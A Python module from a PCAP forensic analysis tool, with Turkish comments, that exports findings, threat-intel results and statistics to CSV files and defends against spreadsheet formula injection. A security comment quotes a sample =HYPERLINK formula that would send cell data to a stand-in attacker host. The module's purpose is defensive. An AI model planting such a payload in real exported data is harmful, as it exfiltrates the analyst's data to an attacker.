# modules/exporters/csv_exporter.py
"""
Automated PCAP Forensic Analysis Tool - CSV export.

NEDEN ÜÇ DOSYA: CSV tek bir düz tablodur; farklı şekilli üç veri kümesini
(bulgular, TI sonuçları, istatistikler) tek dosyaya sıkıştırmanın tek yolu
"bölüm başlıkları" koyup dosyayı yarı yapılandırılmış hale getirmektir --
ki bu, dosyayı hem CSV ayrıştırıcıları hem de Excel için bozar. Bu yüzden
her tablo kendi dosyasına, TEK ve TUTARLI bir şema ile yazılır:

    <capture>_<özet>_findings.csv       bulgu başına bir satır
    <capture>_<özet>_threat_intel.csv   (IP x sağlayıcı) başına bir satır
    <capture>_<özet>_statistics.csv     metrik başına bir satır (uzun/tidy biçim)

İstatistikler "uzun biçimde" (category, key, value) yazılır çünkü içerdiği
alanların şekli birbirinden farklıdır: skaler toplamlar, protokol dağılımı,
Top-N listeleri ve zaman çizelgesi. Geniş biçimde her biri ayrı bir sütun
grubu isterdi; uzun biçim hepsini tek şemayla taşır ve Excel'de pivot
tablosuna doğrudan girdi olur.

Bulgular burada da (JSON'da olduğu gibi) HAM yazılır -- rapor görünümündeki
gruplama uygulanmaz. CSV'nin varlık sebebi satır satır süzme/pivotlamadır;
gruplanmış veri bunu imkânsız kılar.
"""
import csv
import json
import logging
import re
from collections.abc import Iterable, Sequence
from dataclasses import asdict
from datetime import UTC, datetime
from pathlib import Path
from typing import Any, ClassVar, Final

from modules.exporters.base import Exporter, ExportError, ExportPayload
from modules.exporters.json_exporter import _json_default
from modules.intel_consensus import summarize_threat_intel
from modules.models import AnalysisDetails, GeneralStatistics, ThreatFinding
from modules.output_paths import display_name

logger = logging.getLogger(__name__)

# Excel, BOM'suz bir UTF-8 CSV'yi sistemin eski ANSI kod sayfasıyla açar ve
# Türkçe karakterleri bozar ("Şüpheli" -> "Ã…Å¸Ã¼pheli"). BOM'lu UTF-8
# (utf-8-sig) hem Excel'de hem de standart CSV ayrıştırıcılarında doğru
# okunur; adli çıktının en yaygın tüketicisi Excel olduğu için bu seçildi.
_CSV_ENCODING: Final[str] = "utf-8-sig"

# Üç durumlu `is_malicious` alanının CSV karşılıkları. None için boş hücre
# BİLİNÇLİ OLARAK kullanılmaz: boş hücre "veri yok" ile "false" arasında
# ayrım yapmayan bir okuyucuda sessizce "temiz" diye yorumlanabilir --
# projenin en çok önem verdiği hata sınıfı tam olarak budur.
_TRISTATE_LABELS: Final[dict[bool | None, str]] = {
    True: "true",
    False: "false",
    None: "unknown",
}

_FINDINGS_HEADER: Final[tuple[str, ...]] = (
    "rule_id",
    "severity",
    "title",
    "source",
    "destination",
    "timestamp_epoch",
    "timestamp_iso",
    "description",
    "evidence_json",
)

_THREAT_INTEL_HEADER: Final[tuple[str, ...]] = (
    "ip",
    "consensus_label",
    "consensus_detail",
    "total_providers",
    "answered_providers",
    "malicious_providers",
    "provider",
    "is_malicious",
    "raw_score",
    "confidence",
    "categories",
    "last_seen",
    "queried_at",
    "error_code",
    "error_message",
)

_STATISTICS_HEADER: Final[tuple[str, ...]] = ("category", "key", "value")

# GÜVENLİK: CSV formül enjeksiyonu (CWE-1236). Excel/LibreOffice, bir hücrenin
# içeriği bu karakterlerden biriyle başlıyorsa onu VERİ değil FORMÜL olarak
# değerlendirir. `csv.writer` bu duruma karşı koruma sağlamaz -- yalnızca
# tırnaklar, elektronik tablo ise tırnağı ayrıştırma sırasında zaten kaldırır.
#
# Bu çıktıdaki hücrelerin bir kısmı dış kaynaklıdır: `categories` sütunu
# AlienVault OTX'in pulse etiketlerinden gelir ve bunlar topluluk tarafından
# yazılan SERBEST METİNDİR. Ücretsiz bir OTX hesabı açan saldırgan, kendi
# IP'sini içeren bir pulse'a `=HYPERLINK("https://evil.tld/?d="&A1,"Aç")` gibi
# bir etiket koyup o IP ile trafik üretirse, capture'ı analiz eden kişi CSV'yi
# Excel'de açtığında formül çalışır: adli tablodaki veri saldırganın sunucusuna
# sızdırılabilir ya da DDE ile komut çalıştırma istemi gösterilebilir.
#
# Sanitizasyon tek tek sütunlara değil, `_write_csv` içinde TÜM hücrelere
# uygulanır: böylece bugün güvenli olan sütunlar (ör. IP ile başlayan
# `description`) ileride değişse ya da yeni bir sütun eklense bile koruma
# kendiliğinden geçerli olur -- güvenlik tesadüfe değil kurguya bağlansın.
_FORMULA_TRIGGER_PREFIXES: Final[tuple[str, ...]] = ("=", "+", "-", "@", "\t", "\r")

# Tek tırnak öneki elektronik tablolarda "bunu metin olarak ele al" anlamına
# gelir ve hücre görüntülenirken gösterilmez. Değer SİLİNMEZ, yalnızca
# etkisizleştirilir; adli çıktıda kanıtın kaybolmaması bundan daha önemlidir.
# Sekme ve satır sonu hücrenin kendi içeriği olabilir, tırnaklama onları korur.
_CONTROL_CHARACTERS: Final = re.compile(r"[\x00-\x08\x0b\x0c\x0e-\x1f\x7f-\x9f]")

_FORMULA_ESCAPE_PREFIX: Final[str] = "'"


def _defuse_formula(value: Any) -> Any:
    """Elektronik tablonun formül olarak yorumlayacağı hücreleri etkisizleştirir.

    Sayısal değerler (int/float) dokunulmadan geçer: bunlar zaten metin
    olarak yazılmaz ve negatif bir sayının başındaki "-" işaretini kaçırmak
    veriyi bozardı (-5 sayısı "'-5" metnine dönüşürdü).
    """
    if not isinstance(value, str):
        return value
    # Uçbirimde açılan CSV'de ESC/BEL ekranı değiştirebilir; DNS adı bunları saldırgandan taşır.
    value = _CONTROL_CHARACTERS.sub(lambda match: f"\\x{ord(match.group()):02x}", value)
    if not value.startswith(_FORMULA_TRIGGER_PREFIXES):
        return value
    return _FORMULA_ESCAPE_PREFIX + value


def _epoch_to_iso(epoch: float | None) -> str:
    """Epoch zamanı UTC'de, ofset taşıyan ISO 8601 metnine çevirir.

    ``None`` ve parser'ın bozuk zaman damgası sentinel'i (``0.0``) boş hücreye
    çevrilir: 1970-01-01 yazmak, capture'da gerçekten o tarihte bir olay varmış
    izlenimi verir (bkz. statistics.py'deki aynı gerekçe).

    UTC seçilmesi bilinçlidir: HTML ve PDF raporlar zaman damgalarını UTC
    olarak basıyor (bkz. presentation._format_timestamp_value). CSV yerel saati
    kullandığında aynı bulgu iki çıktıda farklı duvar saati gösteriyordu --
    ofset yazıldığı için belirsizlik yoktu ama iki adli belgeyi yan yana
    koyan analist için gereksiz bir uyuşmazlıktı. Ayrıca yerel saat, dosyayı
    ÜRETEN makinenin saat dilimine bağlıdır: aynı capture farklı makinelerde
    farklı CSV üretirdi.
    """
    if not epoch:
        return ""
    try:
        return datetime.fromtimestamp(epoch, tz=UTC).isoformat()
    except (OverflowError, OSError, ValueError):
        logger.warning("CSV: geçersiz zaman damgası biçimlendirilemedi: %r", epoch)
        return ""


def _evidence_to_json(evidence: dict[str, Any]) -> str:
    """Kanıt sözlüğünü tek hücreye sığan kompakt JSON metnine çevirir.

    Ham ``str(dict)`` KULLANILMAZ: Python repr'ı tek tırnak kullanır, ``None``
    /``True`` yazar ve hiçbir standart ayrıştırıcı tarafından okunamaz. JSON,
    hücreyi hem insan tarafından okunur hem de programatik olarak
    ayrıştırılabilir bırakır.
    """
    try:
        return json.dumps(evidence, ensure_ascii=False, sort_keys=True, default=_json_default)
    except (TypeError, ValueError) as exc:
        logger.warning("CSV: kanıt alanı JSON'a çevrilemedi (%s); metin olarak yazılıyor.", exc)
        return json.dumps({"serialization_error": str(exc)}, ensure_ascii=False)


class CSVExporter(Exporter):
    """Bulgu, TI ve istatistik tablolarını üç ayrı CSV dosyasına yazar."""

    name: ClassVar[str] = "csv"

    def export(self, payload: ExportPayload, output_dir: Path) -> list[Path]:
        self._prepare_output_dir(output_dir)

        written: list[Path] = [
            self._write_csv(
                self._target_path(payload, output_dir, "_findings.csv"),
                _FINDINGS_HEADER,
                self._findings_rows(payload.findings),
            ),
            self._write_csv(
                self._target_path(payload, output_dir, "_threat_intel.csv"),
                _THREAT_INTEL_HEADER,
                self._threat_intel_rows(payload),
            ),
            self._write_csv(
                self._target_path(payload, output_dir, "_statistics.csv"),
                _STATISTICS_HEADER,
                # Dosya adındaki kısa özet yeniden adlandırınca kaybolur; delilin
                # tam özeti tablonun içinde de bulunmalı.
                [
                    ("source", "file_name", display_name(payload.source_file)),
                    ("source", "sha256", payload.sha256 or ""),
                    *self._detail_rows(payload.details),
                    *self._statistics_rows(payload.statistics),
                ],
            ),
        ]

        logger.info("CSV export'u oluşturuldu: %d dosya (%s)", len(written), output_dir)
        return written

    @staticmethod
    def _write_csv(output_path: Path, header: Sequence[str], rows: Iterable[Sequence[Any]]) -> Path:
        """Başlık + satırları tek bir CSV dosyasına yazar.

        ``newline=""``: csv modülünün gerektirdiği ayar. Verilmezse Windows'ta
        her satırın arasına boş satır girer (\\r\\r\\n).
        """
        try:
            with output_path.open("w", encoding=_CSV_ENCODING, newline="") as handle:
                writer = csv.writer(handle)
                writer.writerow(header)
                # Her hücre tek bir noktadan geçer (bkz. _defuse_formula):
                # sanitizasyonu satır üreten metotlara bırakmak, yeni bir
                # sütun eklendiğinde unutulmaya açık olurdu.
                writer.writerows(
                    [_defuse_formula(cell) for cell in row] for row in rows
                )
        except OSError as exc:
            raise ExportError(f"CSV çıktısı yazılamadı: {output_path} ({exc})") from exc
        return output_path

    @staticmethod
    def _findings_rows(findings: Sequence[ThreatFinding]) -> list[tuple[Any, ...]]:
        """Bulgu başına bir satır üretir (gruplanmamış, ham)."""
        return [
            (
                finding.rule_id,
                finding.severity.value,
                finding.title,
                finding.source,
                finding.destination or "",
                finding.timestamp if finding.timestamp is not None else "",
                _epoch_to_iso(finding.timestamp),
                finding.description,
                _evidence_to_json(finding.evidence),
            )
            for finding in findings
        ]

    @staticmethod
    def _threat_intel_rows(payload: ExportPayload) -> list[tuple[Any, ...]]:
        """(IP x sağlayıcı) başına bir satır üretir.

        Uzlaşı alanları her satırda TEKRARLANIR (denormalize). Düz bir tabloda
        "IP başına bir kez" yazmanın yolu yoktur; tekrarlama, dosyayı hem
        süzülebilir hem de her satırı kendi başına anlamlı bırakır.
        """
        rows: list[tuple[Any, ...]] = []
        for summary in summarize_threat_intel(payload.threat_intel):
            for result in summary.results:
                rows.append(
                    (
                        summary.ip,
                        summary.consensus_label,
                        summary.consensus_detail,
                        summary.total_providers,
                        summary.answered_providers,
                        summary.malicious_providers,
                        result.source,
                        _TRISTATE_LABELS[result.is_malicious],
                        result.raw_score if result.raw_score is not None else "",
                        result.confidence if result.confidence is not None else "",
                        # Kategoriler tek hücrede; virgül CSV ayracı olduğu için
                        # noktalı virgülle birleştirilir (aksi halde alan
                        # tırnaklanır ve okunabilirliği düşer).
                        "; ".join(result.categories),
                        result.last_seen.isoformat() if result.last_seen else "",
                        result.queried_at.isoformat() if result.queried_at else "",
                        result.provider_error_code.value if result.provider_error_code else "",
                        result.provider_error_message or "",
                    )
                )
        return rows

    @staticmethod
    def _detail_rows(details: AnalysisDetails) -> list[tuple[str, str, Any]]:
        """Analizin eksiksizliğini, istatistiklerden önce gelecek satırlara çevirir."""
        rows: list[tuple[str, str, Any]] = [
            ("failed_rule", failure.rule, failure.error_type) for failure in details.failed_rules
        ]
        if details.intel is not None:
            rows += [
                ("intel_coverage", "public_ip_count", details.intel.public_ip_count),
                ("intel_coverage", "queried_ip_count", details.intel.queried_ip_count),
                ("intel_coverage", "skipped_ip_count", details.intel.skipped_ip_count),
            ]
            rows += [("intel_skipped", reason.value, count) for reason, count in details.intel.skipped]
            rows += [("intel_rate_limited", name, "") for name in details.intel.rate_limited_providers]
        rows += [
            ("setting", name, "; ".join(map(str, value)) if isinstance(value, (list, tuple)) else value)
            for name, value in details.settings.items()
        ]
        rows += [
            ("setting_changed_default", name, "; ".join(map(str, value)) if isinstance(value, (list, tuple)) else value)
            for name, value in details.changed_settings.items()
        ]
        return rows

    @staticmethod
    def _statistics_rows(stats: GeneralStatistics) -> list[tuple[str, str, Any]]:
        """İstatistikleri (category, key, value) uzun biçimine düzleştirir."""
        rows: list[tuple[str, str, Any]] = [
            ("summary", "total_packets", stats.total_packets),
            ("summary", "total_bytes", stats.total_bytes),
            ("summary", "duplicate_packets_excluded", stats.duplicate_packets),
            ("summary", "partly_read_http_requests", stats.partly_read_requests),
            ("summary", "capture_duration_seconds", f"{stats.capture_duration:.6f}"),
            ("summary", "first_packet_time_epoch", stats.first_packet_time or ""),
            ("summary", "last_packet_time_epoch", stats.last_packet_time or ""),
            ("summary", "first_packet_time_iso", _epoch_to_iso(stats.first_packet_time)),
            ("summary", "last_packet_time_iso", _epoch_to_iso(stats.last_packet_time)),
        ]

        rows.extend(("capture_note", str(i), note) for i, note in enumerate(stats.capture_notes, 1))

        distributions = (
            ("protocol_distribution", stats.protocol_distribution),
            ("network_protocol_distribution", stats.network_protocol_distribution),
            ("transport_protocol_distribution", stats.transport_protocol_distribution),
            ("application_protocol_distribution", stats.application_protocol_distribution),
        )
        for category, distribution in distributions:
            # Rapordaki grafiklerle aynı sıra (çoktan aza) korunur ki iki
            # çıktıyı yan yana koyan analist aynı sırayı görsün.
            for key, value in sorted(distribution.items(), key=lambda kv: kv[1], reverse=True):
                rows.append((category, key, value))

        top_lists = (
            ("top_bandwidth_hosts", stats.top_bandwidth_hosts),
            ("top_source_ips", stats.top_source_ips),
            ("top_destination_ips", stats.top_destination_ips),
            ("top_tcp_ports", stats.top_tcp_ports),
            ("top_udp_ports", stats.top_udp_ports),
        )
        for category, entries in top_lists:
            for key, value in entries:
                rows.append((category, str(key), value))

        for position, connection in enumerate(stats.top_connections, 1):
            rows += [("top_connection", f"{position}.{key}", value) for key, value in asdict(connection).items()]
        rows.append(("summary", "tls_site_count", stats.tls_site_count))
        for position, site in enumerate(stats.tls_sites, 1):
            rows += [
                ("tls_site", f"{position}.{key}", "" if value is None else value)
                for key, value in asdict(site).items()
            ]

        # Zaman çizelgesi ham çözünürlükte (bucket başına bir satır) yazılır.
        # Rapordaki tablo okunabilirlik için yeniden örneklenir; CSV'de bu
        # yapılmaz, çünkü buranın amacı veriyi başka bir araçta çizdirmektir.
        for bucket, packet_count in sorted(stats.timeline.items()):
            rows.append(("timeline", str(bucket), packet_count))

        return rows
